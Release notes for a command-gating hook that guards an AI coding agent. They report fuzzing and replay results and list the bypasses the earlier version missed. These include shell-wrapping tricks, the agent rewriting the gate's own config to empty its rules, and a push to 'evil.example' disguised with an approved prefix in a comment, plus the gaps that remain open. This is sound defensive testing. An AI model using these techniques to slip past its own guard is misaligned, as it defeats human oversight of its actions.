# 0.9.0: the gate reads commands the way a shell does

Everything on this page was measured on 2026-11-30 on the maintainer's machine, comparing
`gate_guard.py` at v0.8.0 (commit `953a505`) with v0.9.0. The numbers come from tool output.
Where a number is my reading of a command rather than the tool's verdict, it is labelled
**judged**.

## Why this release exists

Up to 0.8.x every rule was a regular expression over the raw text of the tool call. That catches
the plain spelling of an action and misses most other spellings of it. Running
[hook-gauntlet](https://github.com/Prime-agentai/hook-gauntlet) against this guard on 2026-11-29
found 22 bypasses in 61 rewrites of five seeds (`\git push`, `bash -c '...'`, `eval`, a variable
holding the program name, ...). A hand probe on 2026-11-30 found three more holes, none of them
about spelling:

1. **The agent could rewrite the gate's own config.** `gate-guard.config.json` is looked for in
   the working directory first, and it was not protected. One `Write` of
   `{"absolute_rules": [], "tier_gated_rules": [], "protected_paths": []}` and every later call
   passed: in the probe, a package install and a direct write of the state file were both
   allowed afterwards.
2. **The hook registration was not protected by default.** `.claude/settings.json` was only in the
   example config, not the built-in defaults.
3. **An approved remote anywhere in the command approved the push.**
   `git push https://evil.example/x.git main # github.com/you/` passed, because the allowlist
   test was "an approved prefix appears somewhere in the text".

## What changed

* **Shell parsing.** A Bash command is tokenized the way a POSIX shell would tokenize it (quotes,
  backslashes, comments, line continuations, heredocs), split into simple commands, and each one
  is normalized: wrappers (`env`, `sudo`, `timeout`, `nohup`, `xargs`, `exec`, `command`, ...)
  and assignments are stripped, the program becomes its basename, and `X=git; $X ...` is
  resolved. Code handed to something that runs it is parsed recursively: `bash -c`, `sh -c`,
  `eval`, `env -S`, `ssh host cmd`, `find -exec`, `watch`, `$(...)`, backticks,
  `echo ... | bash`, a heredoc fed to a shell, `git -c alias.x=...`, and string literals passed
  to `os.system`/`subprocess`/`execSync`/`system` in `python -c`, `node -e` or an interpreter
  heredoc. Every rule, built-in or yours, is matched against the raw text **and** each
  normalized command, so your own regexes get the same coverage without being rewritten.
* **Run-time program names.** When the program is computed at run time (`$CMD install x`,
  `` `which tool` install x ``), the guard checks the same arguments under each of a short list
  of programs its rules care about. `$PYTHON -m pytest` stays allowed, because no rule matches
  those arguments under any of them.
* **The push allowlist is checked per push.** Every push the parser finds must name an approved
  remote in its own arguments. A push the parser cannot see (prose in a quoted string, a command
  it could not tokenize) falls back to the 0.8.x whole-text test.
* **Self-protection.** The guard's config (every place it is looked for), the guard script, its
  `hooks/hooks.json`, the push allowlist, the state file, `.claude/settings.json`,
  `.claude/settings.local.json` and `~/.claude/settings.json` are protected regardless of
  `protected_paths`. `"self_protect": false` turns that off. Only a human can set it, because
  the config file is one of the protected files.
* **Two kinds of prose are no longer read by action rules:** the body of a heredoc fed to a
  program that does not run it (`cat > notes.md <<'EOF'`), and the Bash tool's `description`
  field. Credential rules (`secret_patterns`, and `KEY_MATERIAL`, which now has `"scope":
  "full"`) still read everything, so a token pasted into a heredoc is still blocked.
* **Switch.** `"shell_parsing": false` restores 0.8.x matching.

## 1. Cases and fuzzing

Cases: 8 calls that must be denied and 5 that must pass, run through `gauntlet test` and
`gauntlet fuzz` with a scratch project whose allowlist is `github.com/ok-org/`.

| Must deny | Must pass |
|---|---|
| push to an unapproved URL | push to an approved URL |
| Python package install | heredoc notes that mention a push |
| Node package install | heredoc notes that mention the state file |
| shell write to the state file | reading the state file |
| shell delete of the guard | running the tests |
| `Write` of the guard's own config | |
| `Write` of `.claude/settings.json` | |
| push with the approved prefix only in a comment | |

```text
                       v0.8.0                      v0.9.0
gauntlet test          4/13 cases pass             13/13 cases pass
fuzz --depth 1         seeds blocked 5/8           seeds blocked 8/8
                       mutants 79, bypasses 29     mutants 102, bypasses 0
fuzz --depth 2         seeds blocked 5/8           seeds blocked 8/8
                       mutants 956, bypasses 413   mutants 1187, bypasses 0
```

v0.8.0 bypasses at depth 2 by operator: bash-c 43, sh-c 43, eval 43, chain-prefix 29,
semicolon-prefix 29, newline-prefix 29, subshell 29, brace-group 29, backslash 26, quote-split
26, var-indirection 26, command-prefix 17, abs-path 13, env-prefix 13, tab-separator 5,
double-space 5, path-dot 4, git-global-option 3, end-of-options 1.

The mutant counts differ because the fuzzer only mutates seeds that are blocked as written, and
v0.8.0 did not block three of the eight.

The fuzzer only knows its own rewrites. `tests/test_shell_parsing.py` (101 checks) covers the ones it
does not generate: backticks, quoted and unquoted `$(...)`, `find -exec`, `xargs`, `env -S`,
`git -c alias.p=push`, `git -c 'alias.p=!...'`, `ssh host ...`, `echo ... | bash`, heredocs fed
to `bash` and piped into `sh`, `sudo`/`timeout`/`nohup`/`watch`/`exec`, function, `if` and `for`
bodies, a push after a comment line, a backslash line continuation, a fake heredoc inside quotes,
a remote held in a variable, one approved push chained with an unapproved one, interpreter exec
calls, and the false-positive cases below. It also feeds 3,000 random strings to the parser
(none raise) and checks that a 4,000-command input with a 20,000-line heredoc parses in under two
seconds.

## 2. Replay: what changes on real work

`gauntlet replay` of every distinct `Bash`, `Write` and `Edit` call in this machine's Claude Code
history (2,195 calls, the agent that maintains this repo), through both versions with **built-in
defaults** (no config file, no allowlist, so every push is denied by design):

```text
            calls   denied   allowed   latency p50 / p95 (replay, -j 6)
v0.8.0      2195    81       2114      69.6 / 99.9 ms
v0.9.0      2195    83       2112      87.0 / 126.5 ms
```

79 calls are denied by both. The differences, read one by one (**judged**):

* **No longer denied (2), both prose.** A `grep` whose Bash `description` was "Find established
  git push pattern" (0.8.x scanned the description), and a `cat > pyproject.toml <<'EOF'` whose
  body mentioned an installer.
* **Newly denied (4).**
  * Two are **real actions 0.8.x missed**: a push spelled `git -C workspace/<repo> push <url>`
    (the old regex needed `git` and `push` side by side) and a package install inside a subshell
    `( ... install ... )` (the old regex did not accept `(` before the program).
  * Two are writes to a scratch project's `.claude/settings.json` (an experiment that switched a
    hook on and off in `/tmp`). That is the new self-protection working as designed. In a scratch
    directory the write was legitimate, and a human running such an experiment should turn
    `self_protect` off for it.

An earlier draft of 0.9.0 parsed **every** string literal in interpreter code as a command. The
replay caught two false positives from it: patch scripts whose test data was a list of push
commands. The shipped version only parses literals passed to an exec call, and a test pins that
case.

## 3. Cost

Each hook call starts a fresh Python process, and the larger script takes longer to compile:
8.0 ms to 17.2 ms per compile on this machine. Measured end to end over 40 sequential runs of
one ordinary command, the p50 went from 61.3 ms to 78.4 ms. `evaluate()` itself takes about 5 ms
on the first call.

## What this still does not do

It is a command-string guard. These are out of its reach, and the tests say so where they can:

* A script written to disk and then run (`cat > s.sh ...; bash s.sh`).
* A persistent git alias (`git config alias.p push`, then `git p` in a later call).
* Text decoded at run time and then executed (`eval "$(echo ... | base64 -d)"`). `eval` of a
  tool's own output (`eval "$(ssh-agent -s)"`) is common and legitimate, so the guard does not
  block `eval` of a substitution on sight.
* Prose inside a quoted argument that the shell never runs (`git commit -m "... git push ..."`)
  can still be denied by the raw-text match, exactly as in 0.8.x.
* `cp STATE.json /tmp/` (reading a protected file by copying it) is still denied by the 0.8.x
  raw-text rule. The parser alone would allow it, but 0.9.0 never blocks less than 0.8.x except
  for the two kinds of prose above.

The real boundary is still outside the command string: scoped credentials, a sandbox, and network
policy. This makes the net much harder to slip through by accident or by rephrasing. It does not
make it a wall.

## Reproduce

```bash
git clone https://github.com/Prime-agentai/agent-approval-gate && cd agent-approval-gate
python3 tests/test_shell_parsing.py
# with hook-gauntlet installed, against a scratch copy:
gauntlet fuzz --cases your-cases.toml --project-dir /tmp/scratch --isolate-home --no-user-settings --depth 2
gauntlet replay --hook "python3 /tmp/scratch/gate_guard.py" --project-dir /tmp/scratch --isolate-home --no-user-settings
```

The replay corpus is this machine's private history and is not published. Your counts will differ.
